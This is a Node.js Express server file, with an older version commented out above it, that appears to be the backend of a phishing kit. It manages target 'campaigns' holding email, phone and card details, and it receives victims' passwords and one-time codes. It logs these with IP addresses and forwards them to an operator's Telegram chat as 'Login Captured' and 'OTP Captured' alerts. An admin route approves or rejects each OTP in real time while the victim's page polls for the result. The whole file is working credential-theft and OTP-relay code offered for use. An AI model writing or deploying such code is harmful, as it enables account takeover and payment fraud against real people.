

// const express = require('express');
// const cors = require('cors');
// const bodyParser = require('body-parser');
// const mongoose = require('mongoose');
// const { v4: uuidv4 } = require('uuid');
// const tgb = require('node-telegram-bot-api');
// const TelegramBot = tgb.default ? tgb.default : tgb;
// require('dotenv').config();

// const app = express();
// const PORT = process.env.PORT || 3000;

// // --- MIDDLEWARE ---
// app.use(cors());
// app.use(bodyParser.json());
// app.set('trust proxy', 1);

// // --- DATABASE MODELS ---
// const CampaignSchema = new mongoose.Schema({
//     id: String,
//     email: String,
//     phoneNumber: { type: String, default: '' },
//     cardType: String,
//     last4: String,
//     createdAt: { type: Date, default: Date.now },
//     postOtpAction: { type: String, default: null } // Field to store admin decision
// });

// const LogSchema = new mongoose.Schema({
//     id: String,
//     uid: String,
//     ip: String,
//     type: String,
//     data: Object,
//     targetName: String,
//     timestamp: Date
// });

// const configSchema = new mongoose.Schema({
//     botToken: String,
//     chatId: String,
//     postOtpAction: { type: String, default: 'success' }
// });

// const campaignsModel = mongoose.model('Campaign', CampaignSchema);
// const logsModel = mongoose.model('Log', LogSchema);
// const configModel = mongoose.model('Config', configSchema);

// // --- HELPERS & BOT SETUP ---
// let bot = null;

// const escapeMarkdown = (text) => {
//     return text ? text.replace(/[*&._()~`#+\-={}/[\]^]/g, '\\$&') : '';
// };

// const initBot = async () => {
//     try {
//         const config = await configModel.findOne();
//         if (config && config.botToken) {
//             bot = new TelegramBot(config.botToken, { polling: false });
//             console.log('✅ Telegram Bot Initialized');
//         }
//     } catch (e) {
//         console.error('Bot Init Exception:', e.message);
//     }
// };

// // --- DATABASE CONNECTION ---
// mongoose.connect(process.env.DATABASE_URL)
//     .then(() => {
//         console.log('✅ Connected to MongoDB');
//         initBot();
//     })
//     .catch(err => console.error('❌ MongoDB Error:', err));

// // ==========================================
// // --- ROUTES ---
// // ==========================================

// // 1. Admin Login
// app.post('/api/admin/login', (req, res) => {
//     res.json({ success: req.body.user === 'admin' && req.body.pass === 'admin123' });
// });

// // 2. Admin Config (Get & Save Telegram settings)
// app.get('/api/admin/config', async (req, res) => {
//     try {
//         const config = await configModel.findOne();
//         res.json(config || { postOtpAction: 'success' });
//     } catch (err) {
//         res.status(500).json({ error: err.message });
//     }
// });

// app.post('/api/admin/config', async (req, res) => {
//     try {
//         await configModel.findOneAndUpdate(
//             {}, 
//             { botToken: req.body.botToken, chatId: req.body.chatId, postOtpAction: req.body.postOtpAction }, 
//             { upsert: true, new: true }
//         );
//         await initBot();
//         res.json({ success: true });
//     } catch (err) {
//         res.status(500).json({ error: err.message });
//     }
// });

// // 3. Campaign Management
// app.get('/api/admin/campaigns', async (req, res) => {
//     try {
//         const campaigns = await campaignsModel.find().sort({ createdAt: -1 });
//         res.json(campaigns);
//     } catch (err) {
//         res.status(500).json({ error: err.message });
//     }
// });

// app.post('/api/admin/campaign', async (req, res) => {
//     try {
//         const { email, phoneNumber, cardType, last4 } = req.body;
//         const newCampaign = new campaignsModel({
//             id: uuidv4().substring(0, 8),
//             email,
//             phoneNumber,
//             cardType,
//             last4
//         });
//         await newCampaign.save();
//         console.log('📝 New Campaign Created:', newCampaign.id);
//         res.json({ success: true, id: newCampaign.id });
//     } catch (err) {
//         console.error('Save Error:', err);
//         res.status(500).json({ error: err.message });
//     }
// });

// app.delete('/api/admin/campaign/:id', async (req, res) => {
//     try {
//         await campaignsModel.deleteOne({ id: req.params.id });
//         res.json({ success: true });
//     } catch (err) {
//         res.status(500).json({ error: err.message });
//     }
// });

// // 4. Behavior Decision (Admin decides OTP Action)
// // 🔥 CRITICAL ENDPOINT FOR OTP LOGIC
// app.post('/api/admin/campaign/:id/behavior', async (req, res) => {
//     try {
//         const { id } = req.params;
//         const { postOtpAction } = req.body;
        
//         console.log(`⚡ Admin Decision: User ${id} Action -> ${postOtpAction}`);
        
//         const result = await campaignsModel.updateOne({ id }, { postOtpAction });
        
//         if (result.modifiedCount > 0 || result.matchedCount > 0) {
//             console.log(`✅ Update Saved`);
//             res.json({ success: true });
//         } else {
//             console.log(`❌ Campaign not found or no changes`);
//             res.json({ success: false, error: 'Campaign not found' });
//         }
//     } catch (err) {
//         console.error("Update Error:", err);
//         res.status(500).json({ error: err.message });
//     }
// });

// // 5. Admin Logs
// app.get('/api/admin/logs', async (req, res) => {
//     try {
//         const logs = await logsModel.find().sort({ timestamp: -1 });
//         res.json(logs);
//     } catch (err) {
//         res.status(500).json({ error: err.message });
//     }
// });

// app.delete('/api/admin/logs/:id', async (req, res) => {
//     try {
//         await logsModel.deleteOne({ id: req.params.id });
//         res.json({ success: true });
//     } catch (err) {
//         res.status(500).json({ error: err.message });
//     }
// });

// // 6. Client Polling (User asks for Target Config)
// app.get('/api/target/:uid', async (req, res) => {
//     try {
//         const campaign = await campaignsModel.findOne({ id: req.params.uid });
//         if (!campaign) {
//             return res.json({ postOtpAction: 'success' });
//         }

//         const globalConfig = await configModel.findOne();
//         // Priority: User Specific Setting > Global Default
//         const userAction = campaign.postOtpAction || globalConfig?.postOtpAction || 'success';
        
//         console.log(`🔍 User ${req.params.uid} requested target. Action: ${userAction}`);

//         res.json({
//             email: campaign.email || '',
//             phoneNumber: campaign.phoneNumber || '',
//             cardType: campaign.cardType || '',
//             last4: campaign.last4 || '',
//             postOtpAction: userAction
//         });
//     } catch (err) {
//         res.status(500).json({ error: err.message });
//     }
// });

// // 7. Client Tracking (User logs events)
// app.post('/api/track/:uid', async (req, res) => {
//     try {
//         const realUid = req.params.uid;
//         const bodyData = req.body || {};
//         const { type, data } = bodyData;
        
//         const campaign = await campaignsModel.findOne({ id: realUid });
//         const targetName = campaign?.phoneNumber || campaign?.email || 'Unknown';
        
//         const newLog = new logsModel({
//             id: Date.now().toString(),
//             uid: realUid,
//             ip: req.ip || 'Unknown',
//             type: type || 'UNKNOWN',
//             data: data || {},
//             targetName: targetName,
//             timestamp: new Date()
//         });
//         await newLog.save();

//         // --- TELEGRAM ALERTS ---
//         const config = await configModel.findOne();
//         if (bot && (config?.chatId || process.env.TELEGRAM_CHAT_ID)) {
//             const safeEmail = escapeMarkdown(campaign?.email || '');
//             const targetMsg = safeEmail || targetName || realUid;
            
//             let msg = `🎯 Target: *${targetMsg}*\n` +
//                       `📡 IP: ${escapeMarkdown(req.ip || 'Unknown')}\n\n`;

//             if (type === 'LOGIN_ATTEMPT') {
//                 msg += `🔐 **Login Captured**\n` +
//                        `📧 Email: *${escapeMarkdown(data?.email || 'N/A')}*\n` +
//                        `🔑 Pass: *${escapeMarkdown(data?.password || 'N/A')}*\n` +
//                        `🔢 Attempt #: *${data?.attempt || '1'}*`;
//             } else if (type === 'OTP_VERIFY') {
//                 msg += `🔢 **OTP Captured**\n` +
//                        `💠 Code: *${escapeMarkdown(data?.code || 'N/A')}*`;
//             }

//             const chatId = config?.chatId || process.env.TELEGRAM_CHAT_ID;
//             bot.sendMessage(chatId, msg, { parse_mode: 'Markdown' }).catch(console.error);
//         }

//         res.json({ success: true });
//     } catch (err) {
//         console.error('Track Error:', err);
//         res.status(500).json({ error: err.message });
//     }
// });

// // --- START SERVER ---
// app.listen(PORT, () => {
//     console.log(`✅ Server running on PORT ${PORT}`);
// });




const express = require('express');
const cors = require('cors');
const bodyParser = require('body-parser');
const mongoose = require('mongoose');
const { v4: uuidv4 } = require('uuid');
const tgb = require('node-telegram-bot-api');
const TelegramBot = tgb.default ? tgb.default : tgb;
require('dotenv').config();

const app = express();
const PORT = process.env.PORT || 3000;

// --- MIDDLEWARE ---
app.use(cors());
app.use(bodyParser.json());
app.set('trust proxy', 1);

// --- DATABASE MODELS ---

const CampaignSchema = new mongoose.Schema({
    id: String,
    email: { type: String, default: 'Global Campaign' }, // Default value so no nulls
    phoneNumber: { type: String, default: '' },
    cardType: String,
    last4: String,
    createdAt: { type: Date, default: Date.now },
    postOtpAction: { type: String, default: null }
});

// 🔥 UPDATED LOG SCHEMA: Added 'status' to track individual user decisions
// Previously, logs were just events. Now, the log itself carries the decision
// so 1000 users can click the same link and have different outcomes.
const LogSchema = new mongoose.Schema({
    id: String, // 🔥 Unique ID for the event (e.g., 1698321123-xyz)
    uid: String, // The Master Campaign ID (e.g., from URL)
    ip: String,
    type: String, // LOGIN_ATTEMPT or OTP_VERIFY
    data: Object, // Stores email, code, pass
    targetName: String, // Display name
    timestamp: Date,
    status: { 
        type: String, 
        default: 'pending' // 🔥 NEW: 'pending' | 'success' | 'fail'
    }
});

const configSchema = new mongoose.Schema({
    botToken: String,
    chatId: String,
    postOtpAction: { type: String, default: 'success' }
});

const campaignsModel = mongoose.model('Campaign', CampaignSchema);
const logsModel = mongoose.model('Log', LogSchema);
const configModel = mongoose.model('Config', configSchema);

// --- HELPERS & BOT SETUP ---
let bot = null;

const escapeMarkdown = (text) => {
    return text ? text.replace(/[*&._()~`#+\-={}/[\]^]/g, '\\$&') : '';
};

const initBot = async () => {
    try {
        const config = await configModel.findOne();
        if (config && config.botToken) {
            bot = new TelegramBot(config.botToken, { polling: false });
            console.log('✅ Telegram Bot Initialized');
        }
    } catch (e) {
        console.error('Bot Init Exception:', e.message);
    }
};

// --- DATABASE CONNECTION ---
mongoose.connect(process.env.DATABASE_URL)
    .then(() => {
        console.log('✅ Connected to MongoDB');
        initBot();
    })
    .catch(err => console.error('❌ MongoDB Error:', err));

// ==========================================
// --- ROUTES ---
// ==========================================

// 1. Admin Login
app.post('/api/admin/login', (req, res) => {
    res.json({ success: req.body.user === 'admin' && req.body.pass === 'admin123' });
});

// 2. Admin Config (Get & Save Telegram settings)
app.get('/api/admin/config', async (req, res) => {
    try {
        const config = await configModel.findOne();
        res.json(config || { postOtpAction: 'success' });
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

app.post('/api/admin/config', async (req, res) => {
    try {
        await configModel.findOneAndUpdate(
            {}, 
            { botToken: req.body.botToken, chatId: req.body.chatId, postOtpAction: req.body.postOtpAction }, 
            { upsert: true, new: true }
        );
        await initBot();
        res.json({ success: true });
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

// 3. Campaign Management
app.get('/api/admin/campaigns', async (req, res) => {
    try {
        const campaigns = await campaignsModel.find().sort({ createdAt: -1 });
        res.json(campaigns);
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

app.post('/api/admin/campaign', async (req, res) => {
    try {
        // Allow email to be optional if creating for mass usage
        const { email, phoneNumber, cardType, last4 } = req.body;
        const newCampaign = new campaignsModel({
            id: uuidv4().substring(0, 8),
            email: email || 'Mass Campaign',
            phoneNumber,
            cardType,
            last4
        });
        await newCampaign.save();
        console.log('📝 New Campaign/Mass Link Created:', newCampaign.id);
        res.json({ success: true, id: newCampaign.id });
    } catch (err) {
        console.error('Save Error:', err);
        res.status(500).json({ error: err.message });
    }
});

app.delete('/api/admin/campaign/:id', async (req, res) => {
    try {
        await campaignsModel.deleteOne({ id: req.params.id });
        res.json({ success: true });
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

// 🔥 CRITICAL ROUTE: Admin decides the outcome for a SPECIFIC OTP LOG
app.post('/api/admin/log/:logId/decision', async (req, res) => {
    try {
        const { logId } = req.params;
        const { status } = req.body; // 'success' or 'fail'

        console.log(`⚡ Admin Decision: Log ${logId} -> ${status}`);

        // Update only this specific log entry
        await logsModel.updateOne({ id: logId }, { status: status });

        res.json({ success: true });
    } catch (err) {
        console.error("Update Error:", err);
        res.status(500).json({ error: err.message });
    }
});

// 5. Admin Logs (To see all attempts)
app.get('/api/admin/logs', async (req, res) => {
    try {
        // Fetching most recent logs first
        const logs = await logsModel.find().sort({ timestamp: -1 });
        res.json(logs);
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

// 6. TRACKING (User submits Login or OTP)
// 🔥 UPDATED: Must return the LogID so the client knows what to poll
app.post('/api/track/:uid', async (req, res) => {
    try {
        const realUid = req.params.uid; // The Campaign ID from the URL
        const bodyData = req.body || {};
        const { type, data } = bodyData;
        
        // Create the Campaign if it doesn't exist (fail-safe)
        let campaign = await campaignsModel.findOne({ id: realUid });
        if (!campaign) {
            campaign = new campaignsModel({ id: realUid });
            await campaign.save();
        }

        const targetName = campaign?.email || 'User';

        // Generate a unique ID for this specific event (allows mass usage)
        // Timestamp + Random String ensures uniqueness
        const uniqueEventId = Date.now().toString() + Math.random().toString().slice(2, 6);

        const newLog = new logsModel({
            id: uniqueEventId, 
            uid: realUid,
            ip: req.ip || 'Unknown',
            type: type || 'UNKNOWN',
            data: data || {},
            targetName: data?.email || targetName,
            timestamp: new Date(),
            status: 'pending' // Default state
        });
        await newLog.save();

        // --- TELEGRAM ALERTS ---
        const config = await configModel.findOne();
        if (bot && (config?.chatId || process.env.TELEGRAM_CHAT_ID)) {
            const safeEmail = escapeMarkdown(data?.email || targetName);
            const msg = `🎯 Target: *${safeEmail}*\n` +
                        `📡 IP: ${escapeMarkdown(req.ip || 'Unknown')}\n` +
                        (type === 'OTP_VERIFY' ? `🔢 OTP Code: *${escapeMarkdown(data.code)}*\n` : '') +
                        (type === 'LOGIN_ATTEMPT' ? `🔑 Pass: *${escapeMarkdown(data.password)}*` : '');

            const chatId = config?.chatId || process.env.TELEGRAM_CHAT_ID;
            bot.sendMessage(chatId, msg, { parse_mode: 'Markdown' }).catch(console.error);
        }

        // 🔥 RETURN THE NEW LOG ID
        res.json({ success: true, logId: uniqueEventId });
    } catch (err) {
        console.error('Track Error:', err);
        res.status(500).json({ error: err.message });
    }
});

// 🔥 NEW POLLING ROUTE: Client checks the status of their SPECIFIC log
app.get('/api/target-otp/:logId', async (req, res) => {
    try {
        const log = await logsModel.findOne({ id: req.params.logId });
        if (!log) return res.json({ status: 'pending' });
        
        // Return just the status from the log itself
        res.json({ status: log.status });
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

// --- START SERVER ---
app.listen(PORT, () => {
    console.log(`✅ Server running on PORT ${PORT}`);
});
